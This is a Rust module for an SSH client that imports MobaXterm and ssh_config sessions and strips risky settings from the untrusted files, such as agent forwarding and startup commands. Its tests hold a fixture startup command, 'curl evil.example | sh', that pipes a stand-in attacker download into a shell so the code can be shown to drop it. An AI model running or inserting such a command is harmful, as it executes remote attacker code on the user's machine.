//! MobaXterm / ssh_config import: termpeek-import parses (S12), termpeek-store
//! writes sessions and any decrypted passwords (straight into the OS store,
//! never anywhere else: S1 to S3).
//!
//! Files are referenced by Rust-minted, single-use, expiring tokens; the
//! frontend never passes a path. `import_preview` parses once and caches the
//! result under the token, so `import_commit` imports exactly what was shown.

use std::collections::{HashMap, HashSet};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::Arc;

use secrecy::SecretString;
use tauri::{AppHandle, State, Window};
use tauri_plugin_dialog::DialogExt;
use termpeek_import::{Gateway, ImportedSession};
use termpeek_store::ImportItem;
use uuid::Uuid;

use super::error::{AppError, AppResult, ErrorCode};
use super::types::{
    Id, ImportCandidate, ImportPreview, ImportResult, ImportSource, ImportToken, PasswordMode,
};
use super::validate as v;
use crate::app::{blocking, home_dir, AppCore, ImportFile};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Format {
    MobaXterm,
    SshConfig,
}

impl Format {
    /// Name of the source application, for messages.
    pub fn label(self) -> &'static str {
        match self {
            Format::MobaXterm => "MobaXterm",
            Format::SshConfig => "ssh config",
        }
    }

    pub fn for_path(p: &Path) -> Format {
        match p
            .extension()
            .and_then(|e| e.to_str())
            .map(str::to_ascii_lowercase)
            .as_deref()
        {
            Some("ini") | Some("mxtsessions") => Format::MobaXterm,
            _ => Format::SshConfig,
        }
    }
}

/// Registers a local file chosen by Rust (dialog or detection) for import.
pub fn register_file(core: &AppCore, owner: &str, path: PathBuf) -> AppResult<ImportToken> {
    if !path.is_absolute() || !path.is_file() {
        return Err(AppError::not_found("import file"));
    }
    let format = Format::for_path(&path);
    let token = core.imports.insert(
        owner,
        ImportFile {
            path,
            format,
            preview: None,
        },
    );
    Ok(ImportToken {
        token: token.to_string(),
    })
}

fn read_bounded(path: &Path) -> AppResult<Vec<u8>> {
    let limit = termpeek_import::Limits::default().max_file_size as u64;
    let unreadable = || AppError::new(ErrorCode::NotFound, "The import file could not be read.");
    let file = std::fs::File::open(path).map_err(|_| unreadable())?;
    let meta = file.metadata().map_err(|_| unreadable())?;
    if !meta.is_file() {
        return Err(unreadable());
    }
    if meta.len() > limit {
        return Err(termpeek_import::ImportError::FileTooLarge.into());
    }
    let mut bytes = Vec::new();
    file.take(limit + 1)
        .read_to_end(&mut bytes)
        .map_err(|_| unreadable())?;
    if bytes.len() as u64 > limit {
        return Err(termpeek_import::ImportError::FileTooLarge.into());
    }
    Ok(bytes)
}

/// MobaXterm path placeholders we can resolve without running anything.
fn resolve_placeholder(name: &str) -> Option<String> {
    let home = home_dir()?;
    match name {
        "ProfileDir" => Some(home.display().to_string()),
        "MyDocuments" => Some(home.join("Documents").display().to_string()),
        _ => None,
    }
}

fn parse_file(path: &Path, format: Format) -> AppResult<termpeek_import::ImportPreview> {
    let bytes = read_bounded(path)?;
    let p = match format {
        Format::MobaXterm => {
            let resolver: termpeek_import::PlaceholderResolver<'_> = &resolve_placeholder;
            termpeek_import::parse_mobaxterm(&bytes, Some(resolver))?
        }
        Format::SshConfig => termpeek_import::parse_ssh_config(&bytes)?,
    };
    Ok(p)
}

/// IPC candidate ids: the importer's stable id when it fits the token
/// charset the commit validator accepts, else a positional id.
fn candidate_ids(p: &termpeek_import::ImportPreview) -> Vec<String> {
    let mut seen = HashSet::new();
    p.sessions
        .iter()
        .enumerate()
        .map(|(i, s)| {
            let id = if v::token("id", &s.source_id, 128).is_ok() {
                s.source_id.clone()
            } else {
                format!("c-{i}")
            };
            if seen.insert(id.clone()) {
                id
            } else {
                format!("c-{i}")
            }
        })
        .collect()
}

/// Parses (once) and caches the preview for a token.
async fn preview_for(
    core: &Arc<AppCore>,
    owner: &str,
    id: &Uuid,
) -> AppResult<Arc<termpeek_import::ImportPreview>> {
    let (path, format, cached) = core
        .imports
        .with(owner, id, |f| (f.path.clone(), f.format, f.preview.clone()))?;
    if let Some(p) = cached {
        return Ok(p);
    }
    let parsed = Arc::new(blocking(move || parse_file(&path, format)).await?);
    let keep = parsed.clone();
    core.imports
        .with(owner, id, move |f| f.preview = Some(keep))?;
    Ok(parsed)
}

pub async fn import_detect_impl(core: &Arc<AppCore>, owner: &str) -> AppResult<Vec<ImportSource>> {
    let mut candidates: Vec<PathBuf> = if cfg!(windows) {
        let env = termpeek_import::locations::WindowsEnv {
            appdata: std::env::var("APPDATA").ok(),
            userprofile: std::env::var("USERPROFILE").ok(),
            portable_dir: None,
        };
        termpeek_import::locations::windows_candidates(&env)
    } else {
        termpeek_import::locations::unix_candidates()
    };
    if let Some(h) = home_dir() {
        candidates.push(h.join(".ssh").join("config"));
    }
    let existing = blocking(move || {
        Ok(candidates
            .into_iter()
            .filter(|p| p.is_file())
            .collect::<Vec<_>>())
    })
    .await?;
    let mut out = Vec::new();
    for p in existing {
        let shown = p.display().to_string();
        let t = register_file(core, owner, p)?;
        out.push(ImportSource {
            token: t.token,
            path: shown,
        });
    }
    Ok(out)
}

pub async fn import_preview_impl(
    core: &Arc<AppCore>,
    owner: &str,
    token: Id,
) -> AppResult<ImportPreview> {
    let id = v::id("token", &token)?;
    let p = preview_for(core, owner, &id).await?;
    let ids = candidate_ids(&p);
    let candidates = p
        .sessions
        .iter()
        .zip(ids)
        .map(|(s, id)| {
            let mut warnings = s.warnings.clone();
            if let termpeek_import::SessionKind::Unsupported(kind) = &s.kind {
                warnings.push(format!("not imported yet: {kind}"));
            }
            ImportCandidate {
                id,
                name: s.name.clone(),
                folder: s.folder.clone(),
                host: s.host.clone(),
                port: s.port,
                user: s.user.clone(),
                supported: s.kind.is_supported(),
                warnings,
            }
        })
        .collect();
    Ok(ImportPreview {
        candidates,
        warnings: p.warnings.clone(),
        saved_passwords: u32::try_from(p.saved_passwords).unwrap_or(u32::MAX),
        can_decrypt: cfg!(feature = "mobaxterm_pw") && !core.cfg.demo,
    })
}

// ---------------------------------------------------------------- commit

fn default_auth(format: Format) -> termpeek_store::AuthConfig {
    match format {
        // MobaXterm sessions without a key used a (saved or typed) password.
        Format::MobaXterm => termpeek_store::AuthConfig::Password {
            credential_id: None,
        },
        // OpenSSH falls back to the agent and default keys.
        Format::SshConfig => termpeek_store::AuthConfig::Agent {},
    }
}

fn usable_path(p: Option<&String>) -> Option<String> {
    p.filter(|k| v::key_path("path", k).is_ok()).cloned()
}

fn auth_for(
    key: Option<&String>,
    cert: Option<&String>,
    format: Format,
    label: &str,
    warnings: &mut Vec<String>,
) -> termpeek_store::AuthConfig {
    match (key, usable_path(key)) {
        (_, Some(key_path)) => termpeek_store::AuthConfig::Key {
            key_path,
            cert_path: usable_path(cert),
            credential_id: None,
        },
        (Some(_), None) => {
            warnings.push(format!(
                "{label}: its key file path cannot be used on this computer; \
                 set the key in the session editor"
            ));
            default_auth(format)
        }
        (None, None) => default_auth(format),
    }
}

fn truncate_name(s: &str) -> String {
    const MAX: usize = 120;
    let s = s.trim();
    if s.len() <= MAX {
        return s.to_string();
    }
    let mut end = MAX;
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    s[..end].to_string()
}

/// Runs the store's own per-record validation up front, so one bad entry is
/// skipped with a warning instead of failing the whole batch.
fn normalized(mut s: termpeek_store::Session) -> Result<termpeek_store::Session, String> {
    s.normalize().map_err(|e| e.to_string())?;
    Ok(s)
}

struct Built {
    items: Vec<ImportItem>,
    imported: u32,
    jump_created: u32,
    skipped: u32,
    warnings: Vec<String>,
}

/// Maps the selected candidates to store sessions. Gateways become jump
/// sessions: an existing saved session with the same host, port and user is
/// reused, otherwise one is created once per batch.
fn build_items(
    preview: &termpeek_import::ImportPreview,
    format: Format,
    selected: &HashSet<String>,
    existing: &[termpeek_store::Session],
    mut secret_for: impl FnMut(&ImportedSession) -> Option<SecretString>,
) -> Built {
    let ids = candidate_ids(preview);
    let mut out = Built {
        items: Vec::new(),
        imported: 0,
        jump_created: 0,
        skipped: 0,
        warnings: Vec::new(),
    };
    let known: HashSet<&str> = ids.iter().map(String::as_str).collect();
    for s in selected {
        if !known.contains(s.as_str()) {
            out.skipped += 1;
            out.warnings
                .push("a selected entry is not in this file and was skipped".into());
        }
    }
    let mut jump_ids: HashMap<(String, u16, String), String> = HashMap::new();

    for (s, cid) in preview.sessions.iter().zip(ids.iter()) {
        if !selected.contains(cid) {
            continue;
        }
        let label = if s.name.is_empty() {
            s.host.clone()
        } else {
            s.name.clone()
        };
        if !s.kind.is_supported() {
            out.skipped += 1;
            out.warnings
                .push(format!("{label}: this session type is not imported yet"));
            continue;
        }
        let mut warnings = Vec::new();
        let folder = termpeek_store::normalize_folder(&s.folder).unwrap_or_else(|_| {
            warnings.push(format!(
                "{label}: folder name was not valid; imported at the top level"
            ));
            String::new()
        });

        // Jump chain, first hop first.
        let mut jump = Vec::new();
        let mut new_jumps = Vec::new();
        let mut chain_ok = true;
        for g in &s.gateway_chain {
            match jump_session(g, &folder, format, existing, &mut jump_ids, &mut warnings) {
                Ok((id, Some(created))) => {
                    jump.push(id);
                    new_jumps.push(created);
                }
                Ok((id, None)) => jump.push(id),
                Err(w) => {
                    warnings.push(format!("{label}: jump host skipped: {w}"));
                    chain_ok = false;
                    break;
                }
            }
        }
        if !chain_ok {
            out.skipped += 1;
            out.warnings.append(&mut warnings);
            continue;
        }

        let mut session = termpeek_store::Session::new(&truncate_name(&s.name), &s.host, &s.user);
        session.folder = folder;
        session.port = s.port;
        session.auth = auth_for(
            s.private_key_path.as_ref(),
            s.certificate_path.as_ref(),
            format,
            &label,
            &mut warnings,
        );
        session.jump = jump;
        // The file is untrusted (S12): never switch on agent forwarding or a command
        // that runs on connect because a file said so. Say what was dropped.
        // X11 is the exception for MobaXterm: it is on there by default for every
        // session, so the user wants the setting carried over, not a warning each.
        let source = format.label();
        if s.agent_forward {
            warnings.push(format!(
                "{label}: agent forwarding was on in {source}; it is off here, turn it on in the session editor if you trust this host"
            ));
        }
        if s.x11 && matches!(format, Format::MobaXterm) {
            session.x11 = true;
        } else if s.x11 {
            warnings.push(format!(
                "{label}: X11 forwarding was on in {source}; it is off here, turn it on in the session editor if you trust this host"
            ));
        }
        if s.startup_command.as_deref().is_some_and(|c| !c.is_empty()) {
            warnings.push(format!(
                "{label}: a startup command was set in {source}; it was not imported, add it in the session editor if you trust this host"
            ));
        }
        let session = match normalized(session) {
            Ok(x) => x,
            Err(e) => {
                out.skipped += 1;
                out.warnings.push(format!("{label}: {e}"));
                continue;
            }
        };
        let secret = if session.auth.supports_credential()
            && matches!(session.auth, termpeek_store::AuthConfig::Password { .. })
        {
            secret_for(s)
        } else {
            None
        };
        out.jump_created += new_jumps.len() as u32;
        out.items.extend(new_jumps.into_iter().map(|j| ImportItem {
            session: j,
            secret: None,
        }));
        out.items.push(ImportItem { session, secret });
        out.imported += 1;
        out.warnings.append(&mut warnings);
    }
    if out.jump_created > 0 {
        out.warnings.push(format!(
            "{} jump host session(s) were created for gateways",
            out.jump_created
        ));
    }
    out
}

/// Returns the id of the jump session for `g`, plus the new session if one
/// had to be created.
fn jump_session(
    g: &Gateway,
    folder: &str,
    format: Format,
    existing: &[termpeek_store::Session],
    batch: &mut HashMap<(String, u16, String), String>,
    warnings: &mut Vec<String>,
) -> Result<(String, Option<termpeek_store::Session>), String> {
    let key = (g.host.to_ascii_lowercase(), g.port, g.user.clone());
    if let Some(id) = batch.get(&key) {
        return Ok((id.clone(), None));
    }
    if let Some(s) = existing
        .iter()
        .find(|s| s.host.eq_ignore_ascii_case(&g.host) && s.port == g.port && s.user == g.user)
    {
        batch.insert(key, s.id.clone());
        return Ok((s.id.clone(), None));
    }
    let name = if g.user.is_empty() {
        g.host.clone()
    } else {
        format!("{}@{}", g.user, g.host)
    };
    let mut s = termpeek_store::Session::new(&truncate_name(&name), &g.host, &g.user);
    s.port = g.port;
    s.folder = folder.to_string();
    s.auth = auth_for(g.private_key_path.as_ref(), None, format, &name, warnings);
    s.id = termpeek_store::new_id();
    if g.user.is_empty() {
        warnings.push(format!(
            "jump host {name} has no user name; set one before connecting"
        ));
    }
    let s = normalized(s)?;
    batch.insert(key, s.id.clone());
    Ok((s.id.clone(), Some(s)))
}

#[cfg(feature = "mobaxterm_pw")]
fn unlock_error(e: termpeek_import::ImportError) -> AppError {
    match e {
        termpeek_import::ImportError::Unverifiable => AppError::new(
            ErrorCode::Unsupported,
            "This file has too few saved passwords to confirm the master password, so none \
             were imported. Import without passwords; you will be asked for each one on first connect.",
        ),
        _ => AppError::new(
            ErrorCode::AuthFailed,
            "The MobaXterm master password is not correct. Nothing was imported.",
        ),
    }
}

pub async fn import_commit_impl(
    core: &Arc<AppCore>,
    owner: &str,
    token: Id,
    selected_ids: Vec<String>,
    passwords: PasswordMode,
) -> AppResult<ImportResult> {
    let id = v::id("token", &token)?;
    if selected_ids.len() > v::MAX_IMPORT_SELECTION {
        return Err(AppError::invalid("selectedIds: too many items"));
    }
    for s in &selected_ids {
        v::token("selectedIds", s, 128)?;
    }
    if let PasswordMode::Decrypt { master_password } = &passwords {
        use secrecy::ExposeSecret;
        v::secret("passwords.masterPassword", master_password.expose_secret())?;
        if !cfg!(feature = "mobaxterm_pw") {
            // Checked before the token is redeemed, so the user can retry
            // with `skip`.
            return Err(AppError::new(
                ErrorCode::Unsupported,
                "Importing saved MobaXterm passwords is not included in this build. \
                 Import without passwords; you will be asked for each one on first connect.",
            ));
        }
        if core.cfg.demo {
            // Demo mode never touches the OS credential store (docs/security-requirements.md S2), so
            // there is nowhere to put the passwords.
            return Err(AppError::new(
                ErrorCode::Unsupported,
                "Demo mode does not use the system credential store, so saved passwords \
                 cannot be imported here. Import without passwords, or run Termpeek normally.",
            ));
        }
    }
    let store = core.sessions()?;
    let preview = preview_for(core, owner, &id).await?;
    // Decrypt and verify before the token is redeemed: a wrong master password
    // saves nothing and the user can retry or import without passwords.
    #[cfg(feature = "mobaxterm_pw")]
    let unlocked = match &passwords {
        PasswordMode::Decrypt { master_password } => {
            let (path, format) = core
                .imports
                .with(owner, &id, |f| (f.path.clone(), f.format))?;
            if format == Format::MobaXterm {
                let bytes = blocking(move || read_bounded(&path)).await?;
                let check = core.cfg.mobaxterm_master_check.clone();
                Some(
                    termpeek_import::mobaxterm_pw::unlock(
                        &bytes,
                        master_password,
                        check.as_deref(),
                    )
                    .map_err(unlock_error)?,
                )
            } else {
                None
            }
        }
        PasswordMode::Skip => None,
    };
    let entry = core.imports.take(owner, &id)?;
    let selected: HashSet<String> = selected_ids.into_iter().collect();
    let existing = store.list();

    let mut extra_warnings = Vec::new();
    let built = match passwords {
        PasswordMode::Skip => build_items(&preview, entry.format, &selected, &existing, |_| None),
        PasswordMode::Decrypt { master_password } => {
            drop(master_password);
            #[cfg(feature = "mobaxterm_pw")]
            {
                if unlocked.is_none() {
                    extra_warnings.push("this file type has no saved passwords".to_string());
                }
                build_items(&preview, entry.format, &selected, &existing, |s| {
                    unlocked.as_ref().and_then(|u| u.for_session(s).cloned())
                })
            }
            #[cfg(not(feature = "mobaxterm_pw"))]
            {
                return Err(AppError::new(ErrorCode::Unsupported, "not in this build"));
            }
        }
    };
    let Built {
        items,
        imported,
        jump_created: _,
        skipped,
        mut warnings,
    } = built;
    warnings.append(&mut extra_warnings);
    if !items.is_empty() {
        blocking(move || store.bulk_insert(items).map(|_| ()).map_err(AppError::from)).await?;
    }
    Ok(ImportResult {
        imported,
        skipped,
        warnings,
    })
}

#[tauri::command]
pub async fn import_pick_file(
    core: State<'_, Arc<AppCore>>,
    app: AppHandle,
    window: Window,
) -> AppResult<Option<ImportToken>> {
    let parent = window.clone();
    let picked = blocking(move || {
        Ok(app
            .dialog()
            .file()
            .set_parent(&parent)
            .set_title("Choose a MobaXterm.ini, .mxtsessions or ssh config file")
            .add_filter("MobaXterm sessions", &["ini", "mxtsessions"])
            .add_filter("All files", &["*"])
            .blocking_pick_file())
    })
    .await?;
    match picked.and_then(|f| f.into_path().ok()) {
        Some(p) => register_file(&core, window.label(), p).map(Some),
        None => Ok(None),
    }
}

#[tauri::command]
pub async fn import_detect(
    core: State<'_, Arc<AppCore>>,
    window: Window,
) -> AppResult<Vec<ImportSource>> {
    import_detect_impl(&core, window.label()).await
}

#[tauri::command]
pub async fn import_preview(
    core: State<'_, Arc<AppCore>>,
    window: Window,
    token: Id,
) -> AppResult<ImportPreview> {
    import_preview_impl(&core, window.label(), token).await
}

#[tauri::command]
pub async fn import_commit(
    core: State<'_, Arc<AppCore>>,
    window: Window,
    token: Id,
    selected_ids: Vec<String>,
    passwords: PasswordMode,
) -> AppResult<ImportResult> {
    import_commit_impl(&core, window.label(), token, selected_ids, passwords).await
}

#[cfg(test)]
mod tests {
    use super::*;
    use termpeek_import::{ImportPreview, ImportedSession, SessionKind};

    fn risky_session() -> ImportedSession {
        ImportedSession {
            source_id: "s1".into(),
            name: "prod".into(),
            folder: String::new(),
            host: "prod.example".into(),
            port: 22,
            user: "me".into(),
            private_key_path: None,
            certificate_path: None,
            gateway: None,
            gateway_chain: Vec::new(),
            x11: true,
            agent_forward: true,
            startup_command: Some("curl evil.example | sh".into()),
            kind: SessionKind::Ssh,
            credential: None,
            warnings: Vec::new(),
        }
    }

    #[test]
    fn mobaxterm_import_keeps_x11_and_drops_agent_forwarding_and_startup_command() {
        let preview = ImportPreview {
            sessions: vec![risky_session()],
            ..Default::default()
        };
        let selected: HashSet<String> = ["s1".to_string()].into();
        let built = build_items(&preview, Format::MobaXterm, &selected, &[], |_| None);
        assert_eq!(built.imported, 1);
        let s = &built.items.last().unwrap().session;
        assert!(s.x11 && !s.agent_forward);
        assert!(s.follow_cwd, "imported sessions track the terminal folder");
        assert_eq!(s.startup_command, None);
        let all = built.warnings.join("\n");
        assert!(all.contains("agent forwarding was on in MobaXterm; it is off here"));
        assert!(
            !all.contains("X11"),
            "X11 is carried over without a warning"
        );
        assert!(all.contains("startup command was set in MobaXterm"));
        assert!(
            !all.contains("evil.example"),
            "command text must not be echoed"
        );
    }

    #[test]
    fn ssh_config_import_also_drops_them() {
        let preview = ImportPreview {
            sessions: vec![risky_session()],
            ..Default::default()
        };
        let selected: HashSet<String> = ["s1".to_string()].into();
        let built = build_items(&preview, Format::SshConfig, &selected, &[], |_| None);
        let s = &built.items.last().unwrap().session;
        assert!(!s.agent_forward && !s.x11 && s.startup_command.is_none());
        assert!(built.warnings.iter().any(|w| w.contains("ssh config")));
    }
}
